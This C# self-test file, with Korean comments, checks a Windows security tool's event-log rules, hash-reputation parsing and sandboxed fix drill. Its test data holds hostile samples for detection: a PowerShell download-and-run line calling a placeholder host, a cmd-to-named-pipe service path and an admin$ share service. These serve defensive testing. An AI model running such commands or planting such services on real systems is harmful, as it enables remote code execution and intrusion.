// 자가 진단(0.9.0에서 추가한 기능): 이벤트 기록 판단, 해시 평판 응답 해석, 조치 시험 순서.
using System;
using System.Collections.Generic;
using SecurityCheck.Core;
using SecurityCheck.Windows;

namespace SecurityCheck.App
{
    public partial class SelfTest
    {
        static EventLite Ev(int id, DateTime when, params string[] pairs)
        {
            EventLite e = new EventLite();
            e.Id = id; e.When = when;
            for (int i = 0; i + 1 < pairs.Length; i += 2) e.Fields[pairs[i]] = pairs[i + 1];
            return e;
        }

        static EventBatch Batch(params EventLite[] events)
        {
            EventBatch b = new EventBatch();
            b.Events.AddRange(events);
            return b;
        }

        void TestEventRules()
        {
            DateTime now = new DateTime(2026, 12, 18, 10, 0, 0);
            EventBatch none = Batch(), denied = new EventBatch(), missing = new EventBatch();
            denied.Denied = true; missing.Missing = true;

            // 로그 삭제
            HardeningItem h = EventRules.LogCleared(none, denied);
            Check("이벤트: 삭제 기록 없음은 양호(보안 로그를 못 읽은 사실은 표시)", h.Status == CheckStatus.Good && h.Detail.Contains("읽을 권한이 없음"), h.Detail);
            h = EventRules.LogCleared(Batch(Ev(104, now, "Channel", "Application", "SubjectUserName", "kim")), none);
            Check("이벤트: 응용 프로그램 로그 삭제는 참고", h.Status == CheckStatus.Info && h.Detail.Contains("Application (kim)"), h.Detail);
            h = EventRules.LogCleared(Batch(Ev(104, now, "Channel", "Microsoft-Windows-PowerShell/Operational")), none);
            Check("이벤트: PowerShell 로그 삭제는 주의", h.Status == CheckStatus.Caution, h.Detail);
            h = EventRules.LogCleared(none, Batch(Ev(1102, now, "SubjectUserName", "admin")));
            Check("이벤트: 보안 로그 삭제는 주의", h.Status == CheckStatus.Caution && h.Detail.Contains("Security (admin)"), h.Detail);
            h = EventRules.LogCleared(denied, denied);
            Check("이벤트: 둘 다 못 읽으면 확인 불가", h.Status == CheckStatus.Unknown, h.Detail);

            // 새 서비스
            Check("이벤트: 임시 폴더의 서비스 파일은 수상함", EventRules.SuspiciousServicePath(@"C:\Users\kim\AppData\Local\Temp\svc.exe") != null, null);
            Check("이벤트: cmd를 서비스로 등록하면 수상함", EventRules.SuspiciousServicePath(@"%COMSPEC% /c echo x > \\.\pipe\y") != null && EventRules.SuspiciousServicePath(@"C:\Windows\System32\cmd.exe /c start x") != null, null);
            Check("이벤트: Program Files·System32의 서비스는 평범함", EventRules.SuspiciousServicePath("\"C:\\Program Files\\Vendor\\agent.exe\" -service") == null && EventRules.SuspiciousServicePath(@"\SystemRoot\System32\drivers\x.sys") == null, null);
            Check("이벤트: 네트워크 경로의 서비스는 수상함", EventRules.SuspiciousServicePath(@"\\10.0.0.5\admin$\a.exe") != null, null);
            h = EventRules.NewServices(Batch(Ev(7045, now, "ServiceName", "Vendor Agent", "ImagePath", @"C:\Program Files\Vendor\agent.exe")));
            Check("이벤트: 평범한 새 서비스는 참고", h.Status == CheckStatus.Info && h.Detail.Contains("Vendor Agent"), h.Detail);
            h = EventRules.NewServices(Batch(Ev(7045, now, "ServiceName", "Vendor Agent", "ImagePath", @"C:\Program Files\Vendor\agent.exe"), Ev(7045, now, "ServiceName", "upd", "ImagePath", @"C:\Users\kim\AppData\Roaming\u.exe")));
            Check("이벤트: 사용자 폴더의 새 서비스는 주의", h.Status == CheckStatus.Caution && h.Detail.Contains("upd") && h.Detail.Contains("살펴볼 것 1개"), h.Detail);
            h = EventRules.NewServices(Batch(Ev(7045, now, "ServiceName", "Upd", "ImagePath", @"C:\Program Files\A\u.exe"), Ev(7045, now, "ServiceName", "Agent", "ImagePath", @"C:\Program Files\A\a.exe"), Ev(7045, now, "ServiceName", "Upd", "ImagePath", @"C:\Program Files\A\u.exe")));
            Check("이벤트: 같은 이름의 서비스는 한 번만 적고 횟수를 붙임", h.Detail.Contains("3개: Upd ×2, Agent") && !h.Detail.Contains("외"), h.Detail);
            Check("이벤트: 새 서비스 없음은 양호", EventRules.NewServices(none).Status == CheckStatus.Good, null);

            // 로그온 실패
            Check("이벤트: 보안 로그를 못 읽으면 로그온 실패는 확인 불가", EventRules.LogonFailures(denied).Status == CheckStatus.Unknown, EventRules.LogonFailures(denied).Detail);
            List<EventLite> many = new List<EventLite>();
            for (int i = 0; i < 12; i++) many.Add(Ev(4625, now, "LogonType", "3", "IpAddress", i < 9 ? "203.0.113.7" : "198.51.100.2"));
            many.Add(Ev(4625, now, "LogonType", "2"));
            h = EventRules.LogonFailures(Batch(many.ToArray()));
            Check("이벤트: 네트워크 로그온 실패 12번은 주의, 많은 출처부터 표시", h.Status == CheckStatus.Caution && h.Detail.Contains("203.0.113.7 9번") && h.Detail.Contains("네트워크·원격 12"), h.Detail);
            h = EventRules.LogonFailures(Batch(Ev(4625, now, "LogonType", "2"), Ev(4625, now, "LogonType", "7")));
            Check("이벤트: 이 PC에서 직접 틀린 것만 있으면 참고", h.Status == CheckStatus.Info, h.Detail);
            for (int i = 0; i < 100; i++) many.Add(Ev(4625, now, "LogonType", "10", "IpAddress", "203.0.113.7"));
            Check("이벤트: 원격 로그온 실패 100번 이상은 취약", EventRules.LogonFailures(Batch(many.ToArray())).Status == CheckStatus.Bad, null);

            // 백신 탐지 기록
            Check("이벤트: Defender 기록이 없는 PC는 참고", EventRules.AvDetections(missing).Status == CheckStatus.Info, null);
            Check("이벤트: Defender 탐지 없음은 양호", EventRules.AvDetections(none).Status == CheckStatus.Good, null);
            h = EventRules.AvDetections(Batch(Ev(1116, now, "Threat Name", "Trojan:Win32/Sample", "Path", @"file:_C:\Users\kim\Downloads\a.exe"), Ev(1117, now, "Threat Name", "Trojan:Win32/Sample")));
            Check("이벤트: Defender 탐지 기록은 주의(같은 이름은 한 번만)", h.Status == CheckStatus.Caution && h.Detail.Contains("탐지 1종") && h.Detail.Contains("Trojan:Win32/Sample"), h.Detail);

            // PowerShell
            Func<string, int> score = delegate(string text) { return text.Contains("DownloadString") ? 40 : 0; };
            h = EventRules.PowerShellWarnings(Batch(Ev(4104, now, "ScriptBlockText", "Get-Process")), score, 30);
            Check("이벤트: 규칙에 안 걸린 PowerShell 경고는 참고", h.Status == CheckStatus.Info, h.Detail);
            h = EventRules.PowerShellWarnings(Batch(Ev(4104, now, "ScriptBlockText", "IEX (New-Object Net.WebClient).DownloadString('http://x')")), score, 30);
            Check("이벤트: 규칙에도 걸린 PowerShell 경고는 주의", h.Status == CheckStatus.Caution && h.Detail.Contains("1건"), h.Detail);
            Check("이벤트: 항목마다 이벤트 뷰어를 열 수 있음", h.OpenCommand == "eventvwr.msc" && h.Id == "evt-ps", h.OpenCommand);
            Check("이벤트: 조치 버튼 대상이 아님", !SettingFix.CanFix(h) && !SettingFix.CanFix(EventRules.LogonFailures(Batch(many.ToArray()))), null);

            // XML에서 값 꺼내기
            Dictionary<string, string> f = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase);
            EventLogs.ReadFields("<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System><EventID>7045</EventID></System><EventData><Data Name='ServiceName'>Svc A</Data><Data Name='ImagePath'>C:\\x\\a.exe</Data><Data>이름 없는 값</Data></EventData></Event>", f);
            Check("이벤트: EventData의 값을 이름으로 꺼냄", f.ContainsKey("ServiceName") && f["ServiceName"] == "Svc A" && f["ImagePath"] == "C:\\x\\a.exe" && f["Data2"] == "이름 없는 값", string.Join(",", new List<string>(f.Keys).ToArray()));
            f.Clear();
            EventLogs.ReadFields("<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System/><UserData><LogFileCleared xmlns='http://manifests.microsoft.com/win/2004/08/windows/eventlog'><SubjectUserName>kim</SubjectUserName><Channel>Application</Channel></LogFileCleared></UserData></Event>", f);
            Check("이벤트: UserData의 값을 요소 이름으로 꺼냄", f.ContainsKey("Channel") && f["Channel"] == "Application" && f["SubjectUserName"] == "kim", null);
        }

        sealed class FakeLookup : IHashLookup
        {
            public readonly List<string> Asked = new List<string>();
            public HashInfo Lookup(string sha256)
            {
                Asked.Add(sha256);
                return Reputation.Parse(sha256.StartsWith("a") ? 200 : 404, "{\"FileName\":\"notepad.exe\",\"hashlookup:trust\":75,\"source\":\"NSRL\",\"ProductCode\":{\"ProductName\":\"Windows\"}}");
            }
        }

        void TestReputation()
        {
            string a = new string('a', 64), b = new string('b', 64);
            Check("평판: SHA-256 모양만 받음", Reputation.IsSha256(a) && !Reputation.IsSha256("abc") && !Reputation.IsSha256(new string('g', 64)) && !Reputation.IsSha256(null), null);
            Check("평판: 조회 주소에는 해시만 들어감", Reputation.Url(a.ToUpperInvariant()) == "https://hashlookup.circl.lu/lookup/sha256/" + a, Reputation.Url(a));
            HashInfo known = Reputation.Parse(200, "{\"FileName\":\"notepad.exe\",\"hashlookup:trust\":75,\"source\":\"NSRL\",\"ProductCode\":{\"ProductName\":\"Windows\"}}");
            Check("평판: 목록에 있는 파일의 응답 해석", known.Known && known.Trust == 75 && known.FileName == "notepad.exe" && known.Product == "Windows" && known.Error == null, Reputation.Describe(known));
            Check("평판: 신뢰도 50 이상만 허용 후보", Reputation.LooksKnownGood(known) && !Reputation.LooksKnownGood(Reputation.Parse(200, "{\"hashlookup:trust\":30}")), null);
            HashInfo unknown = Reputation.Parse(404, "{\"message\":\"Non existing SHA-256\"}");
            Check("평판: 404는 목록에 없음(실패가 아님)", !unknown.Known && unknown.Error == null && !Reputation.LooksKnownGood(unknown), Reputation.Describe(unknown));
            Check("평판: 서버 오류와 깨진 응답은 실패로 표시", Reputation.Parse(500, "").Error != null && Reputation.Parse(200, "<html>").Error != null && !Reputation.LooksKnownGood(Reputation.Parse(500, "")), Reputation.Describe(Reputation.Parse(500, "")));
            FakeLookup fake = new FakeLookup();
            Check("평판: 조회기는 받은 해시만 물음", fake.Lookup(a).Known && !fake.Lookup(b).Known && fake.Asked.Count == 2 && fake.Asked[0] == a, null);
            Check("평판: 해시가 아니면 통신 없이 거절", new HttpHashLookup().Lookup("not-a-hash").Error != null, null);
        }

        void TestFixDrill()
        {
            FakeSettings s = new FakeSettings();
            s.Guest = false;
            List<DrillStep> log = FixDrill.Run(s, @"C:\drill");
            int fail = 0;
            foreach (DrillStep step in log) if (!step.Ok) fail++;
            Check("조치 시험: 8개 항목 × (준비·조치·되돌리기) = 24단계가 모두 통과", log.Count == 24 && fail == 0, FixDrill.Report(log, "가짜 설정").Replace("\r\n", " | "));
            Check("조치 시험: 끝나면 원래 상태로 돌려놓음", s.Guest == false && s.Firewall[0] == true && s.Firewall[1] == true && s.Firewall[2] == true && s.ShareList.Count == 0 && s.Reg.Count == 0,
                "Guest " + s.Guest + ", 공유 " + s.ShareList.Count + ", 레지스트리 값 " + s.Reg.Count);
            Check("조치 시험: Sandbox가 아닌 곳에서는 실행을 거부", !FixDrillRun.InSandbox, Environment.UserName);
        }

        void TestEventLogsLive()
        {
            DateTime t0 = DateTime.Now;
            List<HardeningItem> items = EventLogs.Run(null, Scoring.CautionAt);
            Check("이벤트 기록 5종 읽기", items.Count == 5, (DateTime.Now - t0).TotalSeconds.ToString("0.0") + "초");
            foreach (HardeningItem h in items) Line("  [" + HardeningItem.StatusText(h.Status) + "] " + h.Title + " — " + h.Detail);
            HardeningItem svc = items.Find(delegate(HardeningItem h) { return h.Id == "evt-service"; });
            Check("시스템 로그는 일반 권한으로도 읽힘", svc != null && svc.Status != CheckStatus.Unknown, svc == null ? "" : svc.Detail);
        }
    }
}
